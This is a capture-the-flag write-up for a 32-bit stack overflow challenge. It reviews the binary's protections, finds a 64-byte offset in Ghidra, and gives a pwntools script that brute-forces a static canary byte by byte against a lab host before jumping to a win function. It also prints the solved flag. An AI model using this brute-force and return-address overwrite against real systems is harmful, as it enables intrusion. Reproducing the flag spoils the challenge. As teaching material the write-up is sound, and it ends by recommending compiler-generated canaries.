# STACK EXP.
## FILE AND SECURITY CHECKS

![FILE](images/file_bof.png)
Its a 32 bit program  and not stripped 

![CHECKSEC](images/checksec_bof.png)
Its has NX enabled only so shell code injection would not be possible its good that PIE is disabled (we wont be guessing address everytime)

## SOURCE CODE REVIEW 
![CANARY](images/canary_bof.png)
Here in vuln.c you can see it uses a static canary  as a file and its 4 bytes 
Moreover , There is a win function  , A function for canary and a vuln function ofc 
![VULN](images/vuln_bof.png)
SO here it let you choose how many bytes you want to write and the actual data 
we could try overflowing that . futher you can see it uses memcpy to copy and compare the the string inside canary.txt byte by byte .

## EXPLOIT IDEA 
here we can overflow the buffer and then pad the canary to  control the EIP return adddress and its becomes classcic ret2win chall. After finding the offset for the buffer we could later bruteforce the canary byte by bytes and get the flag cuz its smaller and static and i dont think we can leak it anyways . 

## REVERSING 
First we need to find the offset for that we can subtract the hex for the canary from the buffer here is how to find it in ghidra 

![canary](images/canary2_bof.png)

Here it said global canary which is later getting used for calculation so
its hex is 0x14 

![BUFF](images/bof_bof.png)
similarly this is the bufffer why beacuse of the side comments so yeah its 0x54 
subtracting them gave us the offset which is 64 bytes .

![WIN](images/win_bof.png)
Here we can also see the address for the win function as PIE is disabled this wont get randomised eveytime .

## Exploit 
yeah so the exploit is 'A'*64 to overflow the buffer then canary which we can calculate too then extra 16 bytes cause thats the padding to reach RIP than the actuall win address . here is the script :
```python
from pwn import *


context.log_level = 'critical'


host = 'chatelaine.cylabacademy.net' 
port = 22598                         
canary = b''                        
win_addr = 0x08049236                


for i in range(1, 5):                #calculating canary 
    for j in range(256):
        p = remote(host, port)

        p.sendlineafter(b'> ', str(64 + i).encode())
        p.sendlineafter(b'> ', b'A' * 64 + canary + bytes([j]))

        output = p.recvall()
        p.close()

        if b'Smashing' not in output:       
            canary += bytes([j])
            break

#payload
p = remote(host, port)

payload = b'A' * 64 + canary + b'B' * 16 + p32(win_addr)

p.sendlineafter(b'> ', b'200')
p.sendlineafter(b'> ', payload)

print(p.recvall().decode(errors='ignore'))
p.close()
```
![FLAG](images/final_bof.png)

flag : academy{Stat1C_c4n4r13s_4R3_b4D_77f0b53c}

# NOTE 
USE DYNAMIC CANARY BY COMPILER , ITS MUCH SAFER THAN THIS 



